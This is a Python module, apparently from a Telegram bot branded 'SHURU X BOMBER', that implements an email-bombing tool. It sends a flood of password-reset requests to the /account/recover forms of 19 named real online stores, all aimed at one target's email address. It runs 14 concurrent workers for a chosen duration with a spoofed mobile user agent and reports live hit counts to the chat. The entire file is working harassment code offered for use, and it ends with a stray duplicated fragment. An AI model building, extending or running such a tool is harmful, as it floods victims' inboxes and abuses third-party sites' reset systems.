"""gmail_bomber.py — BULK GMAIL BOMBER (Shopify password-reset senders)

Har sender (brand store) target email pe password-reset mail bhejta hai.
Engine user ki chuni hui duration tak continuous chalta hai, aur har sender
ek cycle me HITS_PER_SENDER (5) baar fire hota hai — bilkul custom SMS bomber
jaisa stacked-hit model.
"""
import asyncio
import random
import ssl
import time
from urllib.parse import quote

import aiohttp

try:
    import certifi
    _SSL = ssl.create_default_context(cafile=certifi.where())
except Exception:
    _SSL = True

HITS_PER_SENDER = 5
_WORKERS = 14

_UA = ("Mozilla/5.0 (Linux; Android 13; SM-A336E) AppleWebKit/537.36 "
       "(KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36")

# Verified live Shopify-style password-reset senders
SENDERS = [
    ("Boat", "https://www.boat-lifestyle.com"),
    ("SleepyCat", "https://www.sleepycat.in"),
    ("Chumbak", "https://www.chumbak.com"),
    ("House of Rare", "https://www.thehouseofrare.com"),
    ("Powerlook", "https://www.powerlook.in"),
    ("Aachho", "https://www.aachho.com"),
    ("Glossier", "https://www.glossier.com"),
    ("Kylie Cosmetics", "https://www.kyliecosmetics.com"),
    ("Mango", "https://www.mango.com"),
    ("Bluestone", "https://www.bluestone.com"),
    ("CaratLane", "https://www.caratlane.com"),
    ("Wrogn", "https://www.wrogn.com"),
    ("Ishin", "https://www.ishin.com"),
    ("Andamen", "https://www.andamen.com"),
    ("Puma India", "https://www.pumaindia.com"),
    ("Bata", "https://www.bata.in"),
    ("Nestasia", "https://www.nestasia.in"),
    ("Hunkemoller", "https://www.hunkemoller.in"),
    ("On Running", "https://www.on-running.com"),
]

GMAIL_STOP = {}  # chat_id -> True


async def _hit(sess, domain_url: str, email: str):
    url = domain_url.rstrip("/") + "/account/recover"
    data = {
        "form_type": "recover_customer_password",
        "utf8": "\u2713",
        "email": email,
    }
    headers = {
        "User-Agent": _UA,
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-IN,en;q=0.9",
        "Content-Type": "application/x-www-form-urlencoded",
        "Origin": domain_url,
        "Referer": domain_url + "/account/login",
    }
    try:
        async with sess.post(url, data=data, headers=headers, ssl=_SSL,
                             allow_redirects=False,
                             timeout=aiohttp.ClientTimeout(total=12, connect=5)) as r:
            await r.read()
            return r.status in (200, 201, 302, 303)
    except Exception:
        return False


def sender_count() -> int:
    return len(SENDERS)


async def run_gmail_bomber(bot, chat_id: int, progress_id: int, email: str, duration: int):
    duration = max(10, int(duration))
    deadline = time.time() + duration
    GMAIL_STOP[chat_id] = False

    stats = {"ok": 0, "fail": 0, "sender": {}, "attempts": 0}
    cursor = 0
    lock = asyncio.Lock()
    cursor_lock = asyncio.Lock()
    t0 = time.time()
    n = len(SENDERS)
    order_len = n * HITS_PER_SENDER

    async def _next_sender():
        nonlocal cursor
        async with cursor_lock:
            i = cursor % order_len
            cursor += 1
            return SENDERS[i % n]

    connector = aiohttp.TCPConnector(limit=200, limit_per_host=0, ssl=_SSL,
                                     enable_cleanup_closed=True)
    async with aiohttp.ClientSession(connector=connector) as sess:

        async def worker():
            while time.time() < deadline and not GMAIL_STOP.get(chat_id):
                name, dom = await _next_sender()
                ok = await _hit(sess, dom, email)
                async with lock:
                    stats["attempts"] += 1
                    if ok:
                        stats["ok"] += 1
                    else:
                        stats["fail"] += 1
                    d = stats["sender"].setdefault(name, [0, 0])
                    d[0 if ok else 1] += 1

        async def progress():
            frames = ["◐", "◓", "◑", "◒"]
            sparks = ["🔥", "⚡", "💥", "🔱"]
            while time.time() < deadline and not GMAIL_STOP.get(chat_id):
                await asyncio.sleep(2.0)
                now = time.time()
                el = max(0.1, now - t0)
                left = max(0, int(deadline - now))
                frac = min(1.0, el / duration)
                bar = "█" * int(frac * 14) + "░" * (14 - int(frac * 14))
                rate = int(stats["attempts"] / el)
                passes = cursor // n
                cyc = passes // HITS_PER_SENDER + 1
                pno = passes % HITS_PER_SENDER + 1
                txt = (
                    f"📧 <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗕𝗢𝗠𝗕𝗘𝗥</b> ▸ {sparks[int(now) % 4]} <b>GMAIL BOMBER</b>\n"
                    "<code>╭──────────────────────────╮</code>\n"
                    f"<code>│</code> 📮 <b>Target</b> ▸ <code>{email}</code>\n"
                    f"<code>│</code> 🔥 <b>Mode</b>   ▸ <b>{HITS_PER_SENDER}× HIT / SENDER</b>\n"
                    f"<code>│</code> 🏬 <b>Senders</b>▸ <b>{n}</b> stores live\n"
                    "<code>╰──────────────────────────╯</code>\n\n"
                    f"{frames[int(now * 4) % 4]} <b>𝗟𝗜𝗩𝗘 𝗠𝗔𝗜𝗟 𝗙𝗜𝗥𝗘 𝗥𝗨𝗡𝗡𝗜𝗡𝗚...</b>\n"
                    f"  ▪ ✅ <b>Mails sent</b> ▸ <b>{stats['ok']:,}</b>\n"
                    f"  ▪ ❌ <b>Failed</b>     ▸ <b>{stats['fail']:,}</b>\n"
                    f"  ▪ 🚀 <b>Rate</b>       ▸ <b>{rate:,}/s</b>\n"
                    f"  ▪ 🔁 <b>Cycle</b>      ▸ <b>{cyc}</b>  •  pass <b>{pno}/{HITS_PER_SENDER}</b>\n\n"
                    f"⏱ <code>{bar}</code> <b>{int(frac * 100)}%</b>  •  {left}s left\n"
                    f"🛑 <i>Stop Blast dabao rokne ke liye</i>"
                )
                try:
                    await bot.edit_message_text(txt, chat_id=chat_id, message_id=progress_id,
                                                parse_mode="HTML")
                except Exception:
                    pass

        workers = [asyncio.create_task(worker()) for _ in range(_WORKERS)]
        prog_task = asyncio.create_task(progress())
        try:
            await asyncio.gather(*workers)
        finally:
            prog_task.cancel()
            for w in workers:
                if not w.done():
                    w.cancel()

    el = max(0.1, time.time() - t0)
    rate = int(stats["attempts"] / el)
    top = sorted(stats["sender"].items(), key=lambda kv: -kv[1][0])[:5]
    top_txt = "\n".join(f"  ▪ {nm[:18]}  ✅{v[0]} ❌{v[1]}" for nm, v in top) or "  ▪ —"
    final = (
        f"🏁 <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗕𝗢𝗠𝗕𝗘𝗥</b> ▸ 📧 <b>GMAIL BOMBER FINISHED</b>\n"
        "<code>╭──────────────────────────╮</code>\n"
        f"<code>│</code> 📮 <b>Target</b> ▸ <code>{email}</code>\n"
        f"<code>│</code> ⏱ <b>Run</b>    ▸ <b>{int(el)}s</b>\n"
        f"<code>│</code> 🔥 <b>Power</b>  ▸ <b>{HITS_PER_SENDER}× HIT / SENDER</b>\n"
        "<code>╰──────────────────────────╯</code>\n\n"
        f"  ▪ ✅ <b>Total Mails</b> ▸ <b>{stats['ok']:,}</b>\n"
        f"  ▪ ❌ <b>Failed</b>     ▸ <b>{stats['fail']:,}</b>\n"
        f"  ▪ 🚀 <b>Avg Rate</b>   ▸ <b>{rate:,}/s</b>\n"
        f"  ▪ 🔁 <b>Cycles</b>     ▸ <b>{cursor // max(1, n * HITS_PER_SENDER):,}</b>\n\n"
        "<b>🥇 TOP SENDERS</b>\n"
        f"{top_txt}\n"
        "<code>────────────────────────────</code>\n"
        "<i>🔔 Mail bombing session finished!</i>"
    )
    try:
        await bot.edit_message_text(final, chat_id=chat_id, message_id=progress_id, parse_mode="HTML")
    except Exception:
        try:
            await bot.send_message(chat_id, final, parse_mode="HTML")
        except Exception:
            pass
    return stats["ok"], stats["fail"]
, stats["fail"]
